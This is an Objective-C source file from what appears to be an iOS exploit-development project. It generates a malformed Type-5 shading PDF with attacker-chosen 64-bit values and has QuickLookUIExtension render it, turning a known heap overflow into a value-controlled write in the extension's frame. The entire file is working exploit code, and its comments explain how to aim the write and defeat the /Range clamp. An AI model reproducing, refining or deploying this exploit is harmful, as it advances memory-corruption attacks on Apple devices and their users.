// ---------------------------------------------------------------------------
// AimViaQL.m - carry the 112611 AIMED WRITE into the EXTENSION's frame.
//
// Two things are already proven on this device (24A5380h):
//
//  1. Shading5Force.m writes a CHOSEN 64-bit value: the Type-5 record overflow
//     stores "%.17g" of the double whose IEEE-754 bits are that value, and the
//     module reports "AIMED WRITE CONFIRMED (our address, our page, our value)".
//     The overflow length is 8*R - 40, so R (the /Function's /Range) is the aim
//     dial and the literal is the payload.
//  2. QuickLookTrigger.m makes the SYSTEM render a PDF: QuickLookUIExtension
//     crashes with bug_type 309, reproducibly, from one remote command.
//
// Rendering #1 ourselves proves nothing, because the extension's frame is a
// different frame.  This module does both at once: build the aimed PDF, then
// hand it to QuickLookUIExtension so the overflow walks the EXTENSION's frame
// with OUR value.
//
// Tuning without a rebuild (set with `dvt launch --env`):
//   AIM   - hex 64-bit value to write        (default 0x0000414142434445)
//   NOUT  - /C0 copies, the aim dial          (default 2816)
//   VPR   - vertices per row                  (default 64)
//   ROWS  - vertex rows                       (default 2)
// A recognizable AIM makes the receipt self-identifying: if the extension's
// crash address or a register carries our pattern, the write is value-controlled
// in the extension's frame, which is the whole point of the module.
// ---------------------------------------------------------------------------
#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#import <CoreGraphics/CoreGraphics.h>
#import <QuickLook/QuickLook.h>
#import <stdlib.h>
#import <stdio.h>
#import "Modules.h"
#import "AppDelegate.h"
#import "Util.h"

static uint64_t envHex(const char *key, uint64_t dflt) {
    const char *v = getenv(key);
    if (!v || !*v) return dflt;
    return (uint64_t)strtoull(v, NULL, 0);   // accepts 0x... and decimal
}

static int envInt(const char *key, int dflt) {
    const char *v = getenv(key);
    if (!v || !*v) return dflt;
    return atoi(v);
}

// Self-contained preview plumbing (QuickLookTrigger.m's classes are file-local).
@interface AimItem : NSObject <QLPreviewItem>
@property (nonatomic, strong) NSURL *url;
- (instancetype)initWithURL:(NSURL *)u;
@end

@implementation AimItem
- (instancetype)initWithURL:(NSURL *)u {
    if ((self = [super init])) _url = u;
    return self;
}
- (NSURL *)previewItemURL { return _url; }
@end

@interface AimSrc : NSObject <QLPreviewControllerDataSource>
@property (nonatomic, strong) AimItem *item;
- (instancetype)initWithItem:(AimItem *)i;
@end

@implementation AimSrc
- (instancetype)initWithItem:(AimItem *)i {
    if ((self = [super init])) _item = i;
    return self;
}
- (NSInteger)numberOfPreviewItemsInPreviewController:(QLPreviewController *)c { return 1; }
- (id<QLPreviewItem>)previewController:(QLPreviewController *)c previewItemAtIndex:(NSInteger)i {
    return self.item;
}
@end

// The vertex stream of the PROVEN crasher (crash_shading_type5.pdf, 36 bytes,
// 2 vertices x (x:32b y:32b colour:8b) with VerticesPerRow 2).  Replicated
// byte-for-byte: the only thing this file changes is the /C0 literals.
static const unsigned char kQLVerts[36] = {
    0x10,0x00,0x00,0x00, 0x10,0x00,0x00,0x00, 0x00,0x20,0x00,0x00,
    0x00,0x10,0x00,0x00, 0x00,0x00,0x10,0x00, 0x00,0x20,0x00,0x00,
    0x00,0x00,0x20,0x00, 0x00,0x20,0x00,0x00, 0x00,0x00,0x0a,0x00
};

// Build a Type-5 lattice PDF whose structure is byte-identical to the proven
// QuickLookUIExtension crasher, differing ONLY in the /C0 literals: each is
// "%.17g" of the double whose IEEE-754 bits are AIM, so CGFunctionEvaluate
// stores exactly those 8 bytes per component into the per-vertex record.
//
// R (the /Range dimension) is the aim dial: nc is 1 (/DeviceGray), so any R > 1
// overflows the record's colour area.  The proven crasher uses R = 136.
//
// RANGE is the second dial, and it matters more than it looks: /Range is the
// clamp CoreGraphics applies to the function's output before it is stored.
// The proven crasher uses [0 1], so a literal whose value is outside [0,1] is
// CLAMPED - which is exactly why scanning 60 crash reports never found our AIM:
// the bytes that reached the record were 1.0's, not ours.  Widening /Range to
// [-RB RB] removes the clamp, so the stored bytes are AIM's bits verbatim.
// Build a Type-5 lattice PDF whose structure is byte-identical to the proven
// QuickLookUIExtension crasher, differing ONLY in the /C0 literals.
//
// Component i's literal is "%.17g" of the double whose IEEE-754 bits are
// (base + i*step), so CGFunctionEvaluate stores those exact 8 bytes at
// record + 0x20 + i*8.  With step = 0 every component is the same value (the
// behaviour that was measured and found NOT value-controlled); with step != 0
// the overflow lays a RAMP of distinct values across the extension's frame,
// which is what turns "a write somewhere" into "a write of a chosen value at a
// chosen offset" - the fault address then names the component that landed in
// the pointer slot.
//
// RB is the /Range half-width: the proven crasher's [0 1] clamps an out-of-range
// literal before it is stored, which is why 60 crash reports never contained our
// AIM.  [-RB RB] removes the clamp.
static int write_ql_aimed(const char *path, uint64_t base, uint64_t step,
                          int ncomp, double rb) {
    if (ncomp < 2) ncomp = 2;
    if (ncomp > 4096) ncomp = 4096;
    FILE *f = fopen(path, "wb");
    if (!f) return -1;
    long off[8] = {0};

    fprintf(f, "%%PDF-1.7\n%%\xe2\xe3\xcf\xd3\n");
    off[1] = ftell(f);
    fprintf(f, "1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n");
    off[2] = ftell(f);
    fprintf(f, "2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n");
    off[3] = ftell(f);
    fprintf(f, "3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] "
               "/Resources << /Shading << /Sh1 5 0 R >> >> /Contents 4 0 R >>\nendobj\n");
    off[4] = ftell(f);
    fprintf(f, "4 0 obj\n<< /Length 8 >>\nstream\n /Sh1 sh\nendstream\nendobj\n");
    off[5] = ftell(f);
    fprintf(f, "5 0 obj\n<< /ShadingType 5 /ColorSpace /DeviceGray "
               "/BitsPerCoordinate 32 /BitsPerComponent 8 /VerticesPerRow 2 "
               "/Decode [0 200 0 200 0 1] /Function 6 0 R /Length 36 >>\nstream\n");
    fwrite(kQLVerts, 1, sizeof kQLVerts, f);
    fprintf(f, "\nendstream\nendobj\n");
    off[6] = ftell(f);
    fprintf(f, "6 0 obj\n<< /FunctionType 2 /Domain [0 1] /N 1 /C0 [");
    for (int i = 0; i < ncomp; i++) {
        uint64_t bits = base + (uint64_t)i * step;
        double d; memcpy(&d, &bits, 8);
        fprintf(f, "%s%.17g", i ? " " : "", d);
    }
    fprintf(f, "] /C1 [");
    for (int i = 0; i < ncomp; i++) fprintf(f, "%s%.17g", i ? " " : "", rb);
    fprintf(f, "] /Range [");
    for (int i = 0; i < ncomp; i++) fprintf(f, "%s%.17g %.17g", i ? " " : "", -rb, rb);
    fprintf(f, "] >>\nendobj\n");
    long xref = ftell(f);
    fprintf(f, "xref\n0 7\n0000000000 65535 f \n");
    for (int i = 1; i <= 6; i++) fprintf(f, "%010ld 00000 n \n", off[i]);
    fprintf(f, "trailer\n<< /Size 7 /Root 1 0 R >>\nstartxref\n%ld\n%%%%EOF\n", xref);
    fclose(f);
    return 0;
}

// Present the aimed PDF.  A plain C helper: the caller is a C function, so
// every dial it reports has to be passed in - they used to be read straight out
// of ModAimViaQuickLook's locals, which does not compile.
static void aimqlPresent(NSURL *url, uint64_t aimbase, uint64_t aimstep,
                         int ncomp, double rb, UIViewController *host) {
    QLPreviewController *ql = [[QLPreviewController alloc] init];
    AimItem *item = [[AimItem alloc] initWithURL:url];
    ql.dataSource = [[AimSrc alloc] initWithItem:item];
    ql.modalPresentationStyle = UIModalPresentationFullScreen;
    [host presentViewController:ql animated:YES completion:^{
        AvePost([NSString stringWithFormat:
            @"AIMQL: presented AIMBASE=0x%016llx STEP=0x%016llx R=%d RB=%g - QuickLookUIExtension is overflowing with it",
            (unsigned long long)aimbase, (unsigned long long)aimstep, ncomp, rb]);
    }];
}

NSString *ModAimViaQuickLook(void) {
    NSMutableString *out = [NSMutableString string];
    uint64_t aimbase = envHex("AIM",     0x0000414142434445ULL);
    uint64_t aimstep = envHex("AIMSTEP", 0);
    int      ncomp   = envInt("R", 136);          // the /Range dimension = the aim dial
    double   rb      = 1.0;
    const char *rbe  = getenv("RB");              // /Range half-width: the clamp dial
    if (rbe && *rbe) rb = strtod(rbe, NULL);

    [out appendString:@"aimed Type-5 write, rendered by QuickLookUIExtension\n"];
    [out appendString:[NSString stringWithFormat:
        @"  AIMBASE = 0x%016llx\n  AIMSTEP = 0x%016llx (component i = base + i*step)\n"
        @"  R   = %d (aim dial; nc = 1 for /DeviceGray)\n"
        @"  RB  = %.17g (/Range half-width; 1.0 = the proven crasher's clamp)\n",
        (unsigned long long)aimbase, (unsigned long long)aimstep, ncomp, rb]];
    [out appendString:@"structure: byte-identical to the proven crasher, /C0 literals replaced\n"];

    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory,
                                                          NSUserDomainMask, YES) firstObject];
    NSString *dst  = [docs stringByAppendingPathComponent:@"aim_ql.pdf"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:dst error:nil];

    int rc = write_ql_aimed(dst.fileSystemRepresentation, aimbase, aimstep, ncomp, rb);
    if (rc != 0) {
        [out appendString:[NSString stringWithFormat:@"write_ql_aimed rc=%d\n", rc]];
        return out;
    }
    unsigned long long sz = [fm attributesOfItemAtPath:dst error:nil].fileSize;
    [out appendString:[NSString stringWithFormat:
        @"staged %@ (%llu bytes)\n", dst, sz]];

    NSURL *url = [NSURL fileURLWithPath:dst];
    dispatch_async(dispatch_get_main_queue(), ^{
        @try {
            UIViewController *host = [UIApplication sharedApplication].keyWindow.rootViewController;
            if (!host) { AvePost(@"AIMQL: no host view controller"); return; }
            // A previous preview (ours or the share sheet's) is still on screen
            // after a relaunch: `dvt launch --kill-existing` kills the app, but
            // the presented controller belongs to the OLD instance's window.
            // Presenting on top of it silently does nothing - the guard below
            // used to make every run after the first a no-op.  Dismiss first,
            // then present.
            UIViewController *stale = host.presentedViewController;
            if (stale) {
                [host dismissViewControllerAnimated:NO completion:^{
                    aimqlPresent(url, aimbase, aimstep, ncomp, rb, host);
                }];
            } else {
                aimqlPresent(url, aimbase, aimstep, ncomp, rb, host);
            }
        } @catch (NSException *e) {
            AvePost([NSString stringWithFormat:@"AIMQL threw: %@ / %@", e.name, e.reason]);
        }
    });
    [out appendString:@"QLPreviewController presented - the extension renders the aimed PDF now\n"];
    [out appendString:@"read the receipt with: pymobiledevice3 crash ls / crash pull\n"];
    return out;
}